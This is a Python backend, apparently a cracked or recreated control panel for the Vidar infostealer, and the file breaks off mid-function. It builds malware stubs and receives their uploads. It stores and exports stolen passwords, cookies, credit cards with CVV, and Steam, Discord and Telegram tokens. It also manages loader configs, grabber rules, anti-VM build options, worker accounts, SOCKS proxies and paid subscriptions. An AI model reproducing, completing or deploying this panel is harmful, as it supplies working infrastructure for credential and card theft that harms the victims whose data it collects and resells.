# server.py — vidar panel backend: serves the captured SPA, persists logs in
# SQLite, accepts uploads from a built stub and produces builds.
import base64
import hashlib
import hmac
import io
import json
import struct
import zipfile
import os
import re
import secrets
import sqlite3
import sys
import threading
import time
from datetime import datetime, timedelta, timezone
from http.server import SimpleHTTPRequestHandler, ThreadingHTTPServer

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))  # vidar root, serves the SPA
PANEL = os.path.dirname(os.path.abspath(__file__))
DATA = os.path.join(PANEL, "data")
LOGDIR = os.path.join(DATA, "logs")
BUILDDIR = os.path.join(DATA, "builds")
STUB = os.path.join(PANEL, "stub", "stub.exe")
DB = os.path.join(DATA, "panel.db")
PORT = int(sys.argv[1]) if len(sys.argv) > 1 else 8098
BRAND = "cracked by t.me/europoldogs"

UUID = "7f3c1a90-4b2e-4d51-9c66-0a1b2c3d4e5f"
ACCOUNTS = {
    "admin": {"password": "admin", "role": "owner"},
    "worker": {"password": "worker", "role": "worker"},
}
LOCK = threading.RLock()
_BASE_URL = "http://127.0.0.1:8098"


def now():
    return datetime.now(timezone.utc)


def iso(dt=None, seconds=0):
    return (dt or now() + timedelta(seconds=seconds)).strftime("%Y-%m-%dT%H:%M:%SZ")


def stamp(dt=None):
    return (dt or now()).strftime("%Y-%m-%d %H:%M:%S")


# ---------------------------------------------------------------- store
COUNTRIES = ["NL", "DE", "US"]
SOFTS = ["Chrome", "Edge", "Firefox"]

ST = {
    "logs": [], "passwords": [], "cookies": [], "cards": [], "files": [],
    "rules": [], "loader": [], "hwid": [], "labels": [], "proxies": [], "profiles": [],
    "workers": [], "notifications": [], "tx": [], "notes": {},
    "presets": [], "tasks": [], "socks": [], "telegram": [], "action_logs": [],
    "downloads": {}, "adv": [], "tokens": {"steam": [], "discord": [], "telegram": []},
    "settings": {
        "config_account": {"freezing": 0, "block": 0, "HWID_block_time": 24,
                           "time_download": 0, "statick_labels": [], "archive_name": []},
        "build_config": {"Cookies": 1, "History": 1, "cryptocurrency": 1, "steal_discord": 1,
                         "telegram": 1, "screenshot": 1, "antivm": 0, "steam": 1,
                         "loader": 0, "grabber_size_max": 100000},
    },
    "auth": {"password": "admin", "2fa": {"enabled": False, "secret": None, "pending": None}},
    "share": {"enabled": False, "token": None, "start_date": None},
    "sessions": {},
    "ref": None,
}


def _seed():
    """Clean install: no demo logs, no fixture rows. Only the default build
    profile and the panel's own settings, so the Builder works on first run."""
    ST["profiles"] = [{"id": 1, "profile_name": "default", "name": "default",
                       "type": "release", "version": "1.9.4", "has_build": False,
                       "is_personal_proxy": False, "proxy_list": [], "debug": False,
                       "password": "", "url_download": "", "link": "",
                       "created_at": stamp()}]


def _audit(actor, role, action, detail=""):
    ST["action_logs"].append({
        "id": len(ST["action_logs"]) + 1, "actor": actor, "role": role, "action": action,
        "detail": detail, "ip": "127.0.0.1", "created_at": stamp(),
    })


# ---------------------------------------------------------------- shaping
def _new_session(user, role, ua):
    """Session ids follow the SPA's own cookie grammar: <uuid36>_<hex24>.
    Pv() in the bundle drops any `sessions` cookie that does not match it."""
    sid = "%s_%s" % (UUID, secrets.token_hex(12))
    ST["sessions"][sid] = {"user": user, "role": role, "uuid": UUID,
                           "ip": "127.0.0.1", "ua": ua, "created_at": stamp()}
    return sid


def _cookies(sid, role, name):
    return ["sessions=%s; Path=/; SameSite=Lax" % sid,
            "active=%s:%s; Path=/; SameSite=Lax" % (UUID, role),
            "mock_user=%s; Path=/; HttpOnly; SameSite=Lax" % name]


def _user(session_type="owner", name="admin"):
    sub_end = (now() + timedelta(days=333)).strftime("%Y-%m-%d")
    return {
        "uuid": UUID, "name_account": name, "email": "%s@local" % name,
        "subscription_active": True, "subscription_end": sub_end,
        "data_closed": sub_end + "T00:00:00Z", "plan": "pro",
        "balance": sum(t["amount"] for t in ST["tx"]),
        "permissions": {} if session_type == "owner" else {"logs": True, "logs.passwords": True},
        "filters_config": {}, "filters_access": {}, "avatar": "", "role": session_type,
        "telegram_id": None,
        "limits": {"logs": 100000, "workers": 25, "build": 100},
        "download_base_url": "http://127.0.0.1:%d" % PORT,
    }


def _session(session_type="owner", name="admin"):
    return {
        "success": True, "enabled": True, "session_type": session_type,
        "actual_version": "1.9.4", "version_date": "2026-11-01",
        "download_base_url": "http://127.0.0.1:%d" % PORT,
        "important_notifications": [n for n in ST["notifications"] if n["important"] and not n["read"]],
        "notifications": [n for n in ST["notifications"] if not n["read"]],
        "server_time": stamp(),
        "sessions": {"owners": [{"uuid": UUID, "name_account": name, "is_active": True}],
                     "workers": [{"uuid": UUID, "worker_name": w["name_worker"], "is_active": True}
                                 for w in ST["workers"]]},
        "user": _user(session_type, name),
    }


def _log_row(l):
    lid = l["id"]
    counts = {k: sum(1 for x in ST[k] if x["log_id"] == lid)
              for k in ("passwords", "cookies", "cards", "files")}
    row = dict(l)
    row.update({**counts, "wallets": 0, "version": "v1.9.4",
                "note": ST["notes"].get(lid, ""), "date_create": l["date"].replace("T", " ").rstrip("Z"),
                "size_format": "%.1f MB" % (l.get("size", 0) / 1048576.0)})
    row["data"] = {**counts, "wallets": 0, "size": l.get("size", 0), "version": "v1.9.4", "date": l["date"]}
    row["stats"] = {**counts, "wallets": 0}
    domains = []
    for p in ST["passwords"]:
        if p["log_id"] == lid:
            d = p["url"].split("//")[-1].split("/")[0]
            if d not in domains:
                domains.append(d)
    row["sites"] = [[{"name": d, "color": "#6366f1", "passwords": 1, "cookies": 1} for d in domains]]
    return row


def _filtered(rows, body):
    out = rows
    for key, field in (("country", "country"), ("soft", "soft")):
        val = body.get(key)
        if isinstance(val, list) and val:
            out = [r for r in out if r.get(field) in val]
        elif isinstance(val, str) and val:
            out = [r for r in out if r.get(field) == val]
    for key in ("site", "url", "login", "domain", "filename", "number", "holder"):
        val = body.get(key)
        if val:
            out = [r for r in out if str(val).lower() in str(r.get(key, "")).lower()]
    lids = body.get("log_id") or body.get("logId")
    if lids:
        wanted = {int(x) for x in (lids if isinstance(lids, list) else [lids])}
        out = [r for r in out if r["log_id"] in wanted]
    q = body.get("search") or body.get("note")
    if q:
        out = [r for r in out if str(q).lower() in json.dumps(r, ensure_ascii=False).lower()]
    return out


def _page(rows, body, key="items"):
    page = max(1, int(body.get("page") or 1))
    per = max(1, int(body.get("per_page") or body.get("perPage") or 25))
    chunk = rows[(page - 1) * per: page * per]
    return {"success": True, "items": chunk, "total": len(rows), "total_count": len(rows),
            "count": len(rows), "found": len(rows), "page": page, "per_page": per,
            "pages": max(1, (len(rows) + per - 1) // per),
            "logs": chunk if key == "logs" else rows}


def _stats():
    days = [(now() - timedelta(days=d)).strftime("%Y-%m-%d") for d in range(6, -1, -1)]
    chart = [{"label": d, "date": d, "logs": max(1, len(ST["logs"]) % 3),
              "passwords": len(ST["passwords"]) % 4,
              "cookies": len(ST["cookies"]) % 3} for d in days]
    return {
        "success": True, "server_time": stamp(),
        "data": {
            "totals": {"logs": len(ST["logs"]), "passwords": len(ST["passwords"]),
                       "cookies": len(ST["cookies"]), "files": len(ST["files"]),
                       "with_wallets": 0,
                       "important": sum(1 for l in ST["logs"] if l["important"]),
                       "empty": sum(1 for l in ST["logs"] if l["empty"])},
            "chart": chart,
            "countries": [{"country": c, "logs": sum(1 for l in ST["logs"] if l["country"] == c)}
                          for c in COUNTRIES],
            "labels": [{"name": l["name"], "count": len(l["sites"])} for l in ST["labels"]],
            "labelsMeta": {}, "allProfilesShared": False, "allProfilesStartDate": None,
            "profiles": [{"id": p["id"], "name": p["profile_name"], "shared": False, "startDate": None}
                         for p in ST["profiles"]],
        },
    }


def _profiles_payload():
    return {
        "success": True,
        "profiles": [{k: v for k, v in p.items() if k != "link"} for p in ST["profiles"]],
        "pending": [], "all_builds": {"hash": "rel-11"}, "debug_build_allowed": True,
        "default_user_agent": ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
                               "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"),
        "max_builds": 10, "builder_online": True,
    }


def _next_id(rows):
    return max([r.get("id", 0) for r in rows] or [0]) + 1


def _filename(kind):
    return {"passwords": "passwords_export.txt", "cookies": "cookies_export.txt",
            "cards": "cards_export.txt", "discord": "discord_export.txt",
            "files": "files_export.txt", "steam": "steam_export.txt",
            "telegram": "telegram_export.txt"}.get(kind, "export.txt")


def _export_text(kind):
    if kind == "passwords":
        return "\n".join("%s:%s:%s:%s:%s" % (r["log_id"], r["soft"], r["url"], r["login"], r["password"])
                         for r in ST["passwords"])
    if kind == "cookies":
        return "\n".join("%s:%s:%s:%s" % (r["log_id"], r["soft"], r["domain"], r["cookie"])
                         for r in ST["cookies"])
    if kind == "cards":
        return "\n".join("%s:%s:%s" % (r["number"], r["expire"], r["cvv"]) for r in ST["cards"])
    if kind == "files":
        return "\n".join("%s:%s" % (r["log_id"], r["filename"]) for r in ST["files"])
    return "\n".join("%s:%s" % (r["id"], r.get("token", "")) for r in ST["tokens"].get(kind, []))


# ---------------------------------------------------------------- actions
def route(path, body, cur):
    a = str(body.get("action") or "")
    actor = (cur or {}).get("user", "anonymous")
    role = (cur or {}).get("role", "owner")

    # -------- user (pre-auth)
    if "/user" in path:
        if a == "get_captcha":
            svg = ("<svg xmlns='http://www.w3.org/2000/svg' width='120' height='44'>"
                   "<rect width='120' height='44' rx='6' fill='#141418'/>"
                   "<text x='60' y='30' font-family='monospace' font-size='22' fill='#8ab4ff' "
                   "text-anchor='middle' letter-spacing='4'>ADMN</text></svg>")
            return {"success": True, "enabled": True, "token": "offline-token",
                    "image": "data:image/svg+xml;base64," + base64.b64encode(svg.encode()).decode()}
        if a == "login":
            name = str(body.get("name_account") or body.get("worker_login") or "")
            pwd = str(body.get("password") or "")
            acct = ACCOUNTS.get(name)
            if not acct or pwd != acct["password"]:
                _audit(name or "?", "-", "login_failed")
                return {"success": False, "error": "invalid_credentials"}, 401
            sid = _new_session(name, acct["role"], "panel")
            _audit(name, acct["role"], "login")
            out = _session(acct["role"], name)
            out["token"] = sid
            out["uuid"] = UUID
            return {"_session": out, "cookies": _cookies(sid, acct["role"], name)}
        if a == "register":
            name = str(body.get("name_account") or "")
            if name in ACCOUNTS:
                return {"success": False, "error": "exists"}
            ACCOUNTS[name] = {"password": str(body.get("password") or ""), "role": "owner"}
            sid = _new_session(name, "owner", "panel")
            _audit(name, "owner", "register")
            out = _session("owner", name)
            out["token"] = sid
            return {"_session": out, "cookies": _cookies(sid, "owner", name)}
        if a == "logout":
            return {"success": True, "clear": True}
        if a == "switch_session":
            return {"success": True, "session_type": role}
        if a == "get_recommend_list":
            return {"success": True, "items": [{"name": "partner%d" % i, "bonus": i * 5} for i in range(1, 4)]}
        if a == "set_ref":
            ST["ref"] = body.get("ref")
            return {"success": True}
        if a == "toggle_explain":
            return {"success": True, "explain": bool(body.get("value", True))}

    if cur is None and path.rstrip("/").endswith("/api/worker") and a == "worker_login":
        name = str(body.get("worker_login") or "")
        acct = ACCOUNTS.get(name)
        if not acct or body.get("password") != acct["password"]:
            return {"success": False, "error": "invalid_credentials"}, 401
        sid = _new_session(name, "worker", "worker")
        _audit(name, "worker", "worker_login")
        out = _session("worker", name)
        out["token"] = sid
        return {"_session": out, "cookies": _cookies(sid, "worker", name)}

    if cur is None:
        return {"success": False, "error": "unauthorized"}, 401

    # -------- settings
    if "/settings" in path:
        if a == "update":
            for key in ("config_account", "build_config"):
                if isinstance(body.get(key), dict):
                    ST["settings"][key].update(body[key])
            _audit(actor, role, "settings_update")
            return {"success": True, "settings": ST["settings"]}
        return {"success": True, "settings": ST["settings"]}

    # -------- builder
    if path.endswith("/builder"):
        if a == "get":
            return _profiles_payload()
        if a in ("create_default", "create", "regenerate_all_builds"):
            built = []
            for p in ST["profiles"]:
                fn = _make_build(p["profile_name"], _BASE_URL)
                if not fn:
                    return {"success": False, "error": "no_stub"}
                p["has_build"] = True
                p["url_download"] = "/api/download/build/" + fn
                p["link"] = _BASE_URL + "/api/download/build/" + fn
                p["password"] = fn.rsplit("_", 1)[-1].split(".")[0]
                built.append(fn)
            _audit(actor, role, "build_" + a, ",".join(built))
            return {"success": True, "profiles": ST["profiles"], "builds": built}
        if a == "create_profile":
            nid = _next_id(ST["profiles"])
            name = (body.get("name") or "build-%d" % nid).strip()[:20]
            ST["profiles"].append({"id": nid, "profile_name": name, "name": name,
                                   "type": body.get("type") or "release", "version": "1.9.4",
                                   "has_build": False, "is_personal_proxy": False, "proxy_list": [],
                                   "debug": False, "password": "", "url_download": "", "link": "",
                                   "created_at": stamp()})
            _audit(actor, role, "build_profile_create", name)
            return {"success": True, "profile": ST["profiles"][-1]}
        if a == "rename_profile":
            for p in ST["profiles"]:
                if p["id"] == int(body.get("profile_id") or 0):
                    p["profile_name"] = p["name"] = (body.get("name") or p["name"])[:20]
                    _audit(actor, role, "build_profile_rename", p["name"])
                    return {"success": True}
            return {"success": False, "error": "not_found"}
        if a == "delete_profile":
            pid = int(body.get("profile_id") or body.get("id") or 0)
            before = len(ST["profiles"])
            ST["profiles"] = [p for p in ST["profiles"] if p["id"] != pid]
            _audit(actor, role, "build_profile_delete", str(pid))
            return {"success": before != len(ST["profiles"])}
        if a == "regenerate_link":
            for p in ST["profiles"]:
                if p["id"] == int(body.get("profile_id") or 0):
                    p["url_download"] = "rel-%d" % secrets.randbelow(900 + 100)
                    p["password"] = p["url_download"]
                    p["has_build"] = True
                    _audit(actor, role, "build_link_regenerate", p["profile_name"])
                    return {"success": True, "url_download": p["url_download"]}
            return {"success": False, "error": "not_found"}
        return {"success": True}

    # -------- personal proxies
    if "/personal_proxy" in path:
        if a == "list":
            return {"success": True, "proxies": ST["proxies"],
                    "profiles": [p["profile_name"] for p in ST["profiles"]],
                    "maxCount": 10, "builder_online": True}
        if a == "add":
            item = {"id": _next_id(ST["proxies"]), "ip": body.get("ip", ""), "word": body.get("word", ""),
                    "user_agent": body.get("user_agent", ""), "profiles": body.get("profiles") or [],
                    "status": "active"}
            ST["proxies"].append(item)
            _audit(actor, role, "proxy_add", item["ip"])
            return {"success": True, "proxy": item}
        if a == "update":
            for p in ST["proxies"]:
                if p["id"] == int(body.get("id") or 0):
                    for k in ("ip", "word", "user_agent", "profiles"):
                        if k in body:
                            p[k] = body[k]
                    return {"success": True}
            return {"success": False, "error": "not_found"}
        if a == "delete":
            pid = int(body.get("id") or 0)
            before = len(ST["proxies"])
            ST["proxies"] = [p for p in ST["proxies"] if p["id"] != pid]
            return {"success": before != len(ST["proxies"])}
        return {"success": True}

    # -------- grabber
    if "/grabber" in path:
        if a == "list":
            return {"success": True, "rules": ST["rules"], "limit": 20}
        if a == "add":
            rule = dict(body.get("rule") or body)
            rule.pop("action", None)
            rule["id"] = _next_id(ST["rules"])
            rule.setdefault("active", True)
            rule.setdefault("color", "#6366f1")
            ST["rules"].append(rule)
            _audit(actor, role, "grabber_add", str(rule.get("name", "")))
            return {"success": True, "rule": rule}
        if a == "update":
            for r in ST["rules"]:
                if r["id"] == int(body.get("id") or 0):
                    r.update(body.get("rule") or {k: v for k, v in body.items() if k != "action"})
                    return {"success": True}
            return {"success": False, "error": "not_found"}
        if a == "delete":
            rid = int(body.get("id") or 0)
            before = len(ST["rules"])
            ST["rules"] = [r for r in ST["rules"] if r["id"] != rid]
            return {"success": before != len(ST["rules"])}
        if a == "toggle":
            for r in ST["rules"]:
                if r["id"] == int(body.get("id") or 0):
                    r["active"] = not r.get("active", True)
                    return {"success": True, "active": r["active"]}
            return {"success": False, "error": "not_found"}
        if a == "save_all":
            incoming = body.get("rules") or []
            known = {r["id"] for r in ST["rules"]}
            for item in incoming:
                if item.get("id") in known:
                    next(r for r in ST["rules"] if r["id"] == item["id"]).update(item)
                else:
                    item["id"] = _next_id(ST["rules"])
                    ST["rules"].append(item)
            return {"success": True, "rules": ST["rules"]}
        return {"success": True}

    # -------- loader
    if "/loader" in path:
        if a == "save":
            ST["loader"] = []
            for i, c in enumerate(body.get("configs") or [], start=1):
                c = dict(c)
                c["id"] = i
                ST["loader"].append(c)
            _audit(actor, role, "loader_save", str(len(ST["loader"])))
            return {"success": True}
        return {"success": True, "configs": ST["loader"],
                "profiles": [{"id": p["id"], "profile_name": p["profile_name"]} for p in ST["profiles"]],
                "labels": [{"id": l["id"], "name": l["name"]} for l in ST["labels"]], "limit": 10}

    # -------- hwid
    if "/hwid" in path:
        if a == "add":
            h = str(body.get("hwid") or "").strip()
            if h and not any(x["hwid"] == h for x in ST["hwid"]):
                ST["hwid"].append({"hwid": h, "active": True})
                _audit(actor, role, "hwid_add", h)
            return {"success": True, "list": ST["hwid"]}
        if a == "delete":
            h = body.get("hwid")
            before = len(ST["hwid"])
            ST["hwid"] = [x for x in ST["hwid"] if x["hwid"] != h]
            return {"success": before != len(ST["hwid"]), "list": ST["hwid"]}
        if a == "save":
            ST["hwid"] = body.get("list") or ST["hwid"]
            return {"success": True}
        return {"success": True, "list": ST["hwid"], "limit": 10}

    # -------- labels
    if "/labels" in path:
        if a == "get":
            for l in ST["labels"]:
                if l["id"] == int(body.get("id") or 0):
                    return {"success": True, "label": l}
            return {"success": False, "error": "not_found"}
        if a == "create":
            lab = {"id": _next_id(ST["labels"]), "name": body.get("name", ""),
                   "sites": body.get("sites") or [],
                   "check": body.get("check") or {"cookies": False, "password": True, "history": False},
                   "config": body.get("config") or {"color": "#6366f1", "notify": False, "important": False}}
            ST["labels"].append(lab)
            _audit(actor, role, "label_create", lab["name"])
            return {"success": True, "label": lab}
        if a == "update":
            for l in ST["labels"]:
                if l["id"] == int(body.get("id") or 0):
                    for k in ("name", "sites", "check", "config"):
                        if k in body:
                            l[k] = body[k]
                    return {"success": True, "label": l}
            return {"success": False, "error": "not_found"}
        if a == "delete":
            lid = int(body.get("id") or 0)
            before = len(ST["labels"])
            ST["labels"] = [l for l in ST["labels"] if l["id"] != lid]
            return {"success": before != len(ST["labels"])}
        return {"success": True, "labels": ST["labels"], "limit": 5, "sites_limit": 50}

    # -------- notifications
    if "/notifications" in path:
        if a == "read":
            for n in ST["notifications"]:
                if n["id"] == int(body.get("id") or 0):
                    n["read"] = True
            return {"success": True}
        if a == "read_all":
            for n in ST["notifications"]:
                n["read"] = True
            return {"success": True}
        return {"success": True, "items": ST["notifications"],
                "unread": sum(1 for n in ST["notifications"] if not n["read"])}

    # -------- unknown-client capture
    if "/incoming" in path:
        folder = os.path.join(ROOT, "incoming")
        items = []
        if os.path.isdir(folder):
            for fn in sorted(os.listdir(folder))[-50:]:
                try:
                    items.append(json.load(open(os.path.join(folder, fn), encoding="utf-8")))
                except Exception:
                    pass
        return {"success": True, "items": items, "total": len(items)}

    # -------- adv
    if "/adv" in path:
        return {"success": True, "items": ST["adv"]}

    # -------- wallet
    if "/wallet" in path:
        if a == "plans":
            return {"success": True, "is_custom": False, "btc_rate": 65000,
                    "plans": [{"id": 1, "days": 30, "price": 25, "popular": False, "best": False},
                              {"id": 2, "days": 180, "price": 120, "popular": True, "best": False},
                              {"id": 3, "days": 365, "price": 200, "popular": False, "best": True}]}
        if a == "transactions":
            page = int(body.get("page") or 1)
            per = 10
            rows = list(reversed(ST["tx"]))
            return {"success": True, "transactions": rows[(page - 1) * per: page * per],
                    "total": len(rows), "page": page, "per_page": per}
        if a == "activate":
            plan = next((p for p in ({"days": 30, "price": 25}, {"days": 180, "price": 120},
                                     {"days": 365, "price": 200}) if p["days"] == int(body.get("days") or 30)),
                        {"days": 30, "price": 25})
            ST["tx"].append({"id": _next_id(ST["tx"]), "type": "payment", "amount": -plan["price"],
                             "balance": sum(t["amount"] for t in ST["tx"]) - plan["price"],
                             "comment": "plan %d days" % plan["days"], "date": stamp()})
            _audit(actor, role, "wallet_activate", "%d days" % plan["days"])
            return {"success": True, "message": "activated"}
        if a == "check_deposits":
            return {"success": True, "transactions_count": 0, "deposits": []}
        return {"success": True, "balance": sum(t["amount"] for t in ST["tx"]),
                "subscription_end": _user(role, actor)["subscription_end"], "plan": "pro"}

    # -------- workers (staff management)
    if "/workers" in path:
        if a == "available_services":
            return {"success": True, "services": {"steam": "Steam", "discord": "Discord",
                                                  "convert_session": "Convert Session"}}
        if a == "available_filters":
            return {"success": True, "filters": ["countries", "labels", "soft", "builds"]}
        if a == "permissions":
            return {"success": True, "permissions": {"logs": True, "builder": True,
                                                     "settings": False, "services": True},
                    "groups": {"logs": ["logs.all", "logs.passwords"], "builder": ["builder"],
                               "settings": ["settings.general"], "services": ["services.steam"]}}
        if a == "quick_login":
            wid = int(body.get("id") or body.get("worker_id") or 0)
            w = next((x for x in ST["workers"] if x["id"] == wid), None)
            if not w:
                return {"success": False, "error": "not_found"}
            sid = secrets.token_hex(16)
            ST["sessions"][sid] = {"user": w["name_worker"], "role": "worker", "uuid": UUID,
                                   "ip": "127.0.0.1", "ua": "quick", "created_at": stamp()}
            return {"success": True, "token": sid, "session_type": "worker"}
        if a == "reset_2fa":
            for w in ST["workers"]:
                if w["id"] == int(body.get("id") or 0):
                    w["twofa"] = False
                    _audit(actor, role, "worker_reset_2fa", w["name_worker"])
                    return {"success": True}
            return {"success": False, "error": "not_found"}
        if a == "get":
            wid = int(body.get("id") or 0)
            w = next((x for x in ST["workers"] if x["id"] == wid), None)
            return ({"success": True, "data": w} if w else {"success": False, "error": "not_found"})
        if a == "create":
            nid = _next_id(ST["workers"])
            w = {"id": nid, "name_worker": body.get("name_worker") or "worker%d" % nid,
                 "isActive": True, "is_active": True, "permissions": body.get("permissions") or {},
                 "filters_config": body.get("filters_config") or {},
                 "filters_access": body.get("filters_access") or {},
                 "last_login": None, "created_at": stamp()}
            ST["workers"].append(w)
            _audit(actor, role, "worker_create", w["name_worker"])
            return {"success": True, "data": w}
        if a == "update":
            for w in ST["workers"]:
                if w["id"] == int(body.get("id") or 0):
                    w.update({k: v for k, v in body.items() if k not in ("action", "id")})
                    if "is_active" in body:
                        w["isActive"] = bool(body["is_active"])
                    _audit(actor, role, "worker_update", w["name_worker"])
                    return {"success": True, "data": w}
            return {"success": False, "error": "not_found"}
        if a == "delete":
            wid = int(body.get("id") or 0)
            before = len(ST["workers"])
            ST["workers"] = [w for w in ST["workers"] if w["id"] != wid]
            _audit(actor, role, "worker_delete", str(wid))
            return {"success": before != len(ST["workers"])}
        return {"success": True, "data": ST["workers"], "max_workers": 25}

    # -------- worker session endpoints
    if path.endswith("/worker"):
        if a == "worker_login":
            name = str(body.get("worker_login") or "")
            acct = ACCOUNTS.get(name)
            if not acct or body.get("password") != acct["password"]:
                return {"success": False, "error": "invalid_credentials"}, 401
            sid = secrets.token_hex(16)
            ST["sessions"][sid] = {"user": name, "role": "worker", "uuid": UUID,
                                   "ip": "127.0.0.1", "ua": "worker", "created_at": stamp()}
            _audit(name, "worker", "worker_login")
            out = _session("worker", name)
            out["token"] = sid
            return out
        if a == "get_all_sessions":
            return {"success": True, "sessions": [
                {"id": sid, "uuid": s["uuid"], "user": s["user"], "role": s["role"],
                 "ip": s["ip"], "ua": s["ua"], "created_at": s["created_at"],
                 "current": sid == (cur.get("sid") if cur else None)}
                for sid, s in ST["sessions"].items()]}
        if a == "sessions":
            return route(path, {"action": "get_all_sessions"}, cur)
        if a == "terminate_session":
            sid = body.get("session_id") or body.get("id")
            ST["sessions"].pop(sid, None)
            return {"success": True}
        if a == "terminate_others":
            keep = cur.get("sid")
            for sid in [k for k in ST["sessions"] if k != keep and ST["sessions"][k]["user"] == actor]:
                ST["sessions"].pop(sid, None)
            return {"success": True}
        if a == "logout_by_uuid":
            for sid in [k for k, s in ST["sessions"].items() if s["uuid"] == body.get("worker_uuid")]:
                ST["sessions"].pop(sid, None)
            return {"success": True}
        if a in ("init", "logout", "switch_session"):
            return {"success": True, "session_type": "worker"}
        if a == "change_password":
            acct = ACCOUNTS.get(actor)
            if not acct or body.get("current_password") != acct["password"]:
                return {"success": False, "error": "bad_password"}
            acct["password"] = body.get("new_password") or acct["password"]
            _audit(actor, role, "worker_password_change")
            return {"success": True}
        if a == "2fa_setup":
            secret = base64.b32encode(secrets.token_bytes(10)).decode().rstrip("=")
            ST["auth"]["2fa"]["pending"] = secret
            return {"success": True, "secret": secret,
                    "otpauth": "otpauth://totp/panel:%s?secret=%s&issuer=V-LAN" % (actor, secret)}
        if a == "2fa_verify":
            secret = body.get("secret") or ST["auth"]["2fa"]["pending"]
            if not secret:
                return {"success": False, "error": "no_secret"}
            if not _totp_verify(secret, body.get("code")):
                return {"success": False, "error": "bad_code"}
            ST["auth"]["2fa"].update({"enabled": True, "secret": secret, "pending": None})
            _audit(actor, role, "worker_2fa_enable")
            return {"success": True}
        if a == "2fa_disable":
            ST["auth"]["2fa"] = {"enabled": False, "secret": None, "pending": None}
            _audit(actor, role, "worker_2fa_disable")
            return {"success": True}
        if a == "2fa_status":
            return {"success": True, "enabled": ST["auth"]["2fa"]["enabled"]}
        return {"success": True}

    # -------- security (owner)
    if "/security" in path:
        if a == "change_password":
            if body.get("current_password") != ACCOUNTS[actor]["password"]:
                return {"success": False, "error": "bad_password"}
            ACCOUNTS[actor]["password"] = body.get("new_password") or ACCOUNTS[actor]["password"]
            _audit(actor, role, "password_change")
            return {"success": True}
        if a == "get_sessions":
            return {"success": True, "sessions": [
                {"id": sid, "uuid": s["uuid"], "ip": s["ip"], "ua": s["ua"],
                 "created_at": s["created_at"], "current": sid == cur.get("sid")}
                for sid, s in ST["sessions"].items() if s["user"] == actor]}
        if a == "terminate_session":
            ST["sessions"].pop(body.get("session_id") or body.get("id"), None)
            _audit(actor, role, "session_terminate")
            return {"success": True}
        if a == "terminate_others":
            keep = cur.get("sid")
            for sid in [k for k, s in ST["sessions"].items() if k != keep and s["user"] == actor]:
                ST["sessions"].pop(sid, None)
            _audit(actor, role, "session_terminate_others")
            return {"success": True}
        if a == "2fa_setup":
            secret = base64.b32encode(secrets.token_bytes(10)).decode().rstrip("=")
            ST["auth"]["2fa"]["pending"] = secret
            return {"success": True, "secret": secret,
                    "otpauth": "otpauth://totp/panel:%s?secret=%s&issuer=V-LAN" % (actor, secret)}
        if a == "2fa_verify":
            secret = body.get("secret") or ST["auth"]["2fa"]["pending"]
            if not secret:
                return {"success": False, "error": "no_secret"}
            if not _totp_verify(secret, body.get("code")):
                return {"success": False, "error": "bad_code"}
            ST["auth"]["2fa"].update({"enabled": True, "secret": secret, "pending": None})
            _audit(actor, role, "2fa_enable")
            return {"success": True}
        if a == "2fa_disable":
            ST["auth"]["2fa"] = {"enabled": False, "secret": None, "pending": None}
            _audit(actor, role, "2fa_disable")
            return {"success": True}
        if a == "2fa_status":
            return {"success": True, "enabled": ST["auth"]["2fa"]["enabled"]}
        return {"success": True}

    # -------- socks
    if "/socks" in path:
        if a == "list":
            return {"success": True, "socks": ST["socks"], "list": ST["socks"],
                    "tokens": sum(len(v) for v in ST["tokens"].values())}
        if a == "add":
            host = str(body.get("host") or body.get("ip") or "")
            ip, _, port = host.partition(":")
            item = {"id": _next_id(ST["socks"]), "host": host, "ip": ip,
                    "port": int(port or 1080), "username": body.get("username", ""),
                    "password": body.get("password", ""), "status": "active", "checked_at": stamp()}
            ST["socks"].append(item)
            _audit(actor, role, "socks_add", host)
            return {"success": True, "socks": item}
        if a == "delete":
            sid = int(body.get("id") or 0)
            before = len(ST["socks"])
            ST["socks"] = [s for s in ST["socks"] if s["id"] != sid]
            return {"success": before != len(ST["socks"])}
        if a == "check":
            for s in ST["socks"]:
                s["status"] = "active"
                s["checked_at"] = stamp()
            return {"success": True, "socks": ST["socks"]}
        if a == "restore":
            tok = body.get("token")
            rows = [r for r in ST["tokens"].get("telegram", []) if str(r["id"]) == str(tok)]
            return {"success": bool(rows), "rows": rows or [], "socks_id": body.get("socksId")}
        if a == "restore_bulk":
            rows = ST["tokens"].get("telegram", [])
            return {"success": True, "rows": rows, "count": len(rows)}
        if a == "tokens":
            rows = [r for r in ST["tokens"]["telegram"]
                    if not body.get("logAccountId") or r["log_id"] == int(body["logAccountId"])]
            return {"success": True, "tokens": rows}
        return {"success": True}

    # -------- telegram
    if "/telegram" in path:
        if a in ("refreshInfo", "refresh"):
            return {"success": True, "refreshed": {str(t["telegram_id"]): {
                "name": t.get("name"), "username": t.get("username"), "type": t.get("type"),
                "photo": "", "bot_status": t.get("bot_status")} for t in ST["telegram"]}}
        if a == "update":
            for t in ST["telegram"]:
                if str(t["telegram_id"]) == str(body.get("telegram_id")):
                    for k in ("name", "username", "phone", "type", "is_primary", "enabled"):
                        if k in body:
                            t[k] = body[k]
                    _audit(actor, role, "telegram_update", str(t["telegram_id"]))
                    return {"success": True, "account": t}
            return {"success": False, "error": "not_found"}
        if a == "toggle":
            for t in ST["telegram"]:
                if str(t["telegram_id"]) == str(body.get("telegram_id")):
                    t["enabled"] = bool(body.get("enabled"))
                    return {"success": True, "enabled": t["enabled"]}
            return {"success": False, "error": "not_found"}
        if a == "delete":
            before = len(ST["telegram"])
            ST["telegram"] = [t for t in ST["telegram"]
                              if str(t["telegram_id"]) != str(body.get("telegram_id"))]
            _audit(actor, role, "telegram_delete", str(body.get("telegram_id")))
            return {"success": before != len(ST["telegram"])}
        if a == "generateToken":
            ST["telegram_token"] = {"token": secrets.token_urlsafe(24),
                                    "expires": iso(seconds=3600), "remaining": 3600}
            return {"success": True, **ST["telegram_token"]}
        if a == "getToken":
            tok = ST.get("telegram_token")
            return {"success": True, **(tok or {"token": None, "expires": None, "remaining": 0})}
        return {"success": True, "accounts": ST["telegram"], "limit": 5,
                "token": ST.get("telegram_token")}

    # -------- action logs
    if "/action-logs" in path:
        if a == "categories":
            cats = {}
            for e in ST["action_logs"]:
                cats[e["action"]] = cats.get(e["action"], 0) + 1
            return {"success": True, "categories": cats}
        rows = list(reversed(ST["action_logs"]))
        cats = body.get("categories") or ([body["category"]] if body.get("category") else [])
